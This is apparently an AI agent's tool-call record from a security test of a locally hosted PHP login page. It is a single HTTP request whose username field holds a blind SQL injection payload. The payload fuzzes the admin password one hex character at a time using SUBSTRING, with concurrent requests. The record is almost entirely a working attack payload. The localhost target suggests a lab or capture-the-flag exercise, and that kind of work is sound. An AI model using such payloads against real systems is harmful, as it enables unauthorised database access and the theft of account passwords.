# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":8,"form":{"password":"x12345678","submit":"submit","username":"admin' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),{{params(i)}},1)='{{params(c)}}' -- -"},"fuzztag":true,"max-body-size":0,"max-requests":20,"method":"POST","url":"http://127.0.0.1:32938/index.php","variables":{"c":["0","1","2","3","4","5","6","7","8","9","a","b","c","d","e","f"],"i":[1]}},"identifier":"extract_char_1"}
```

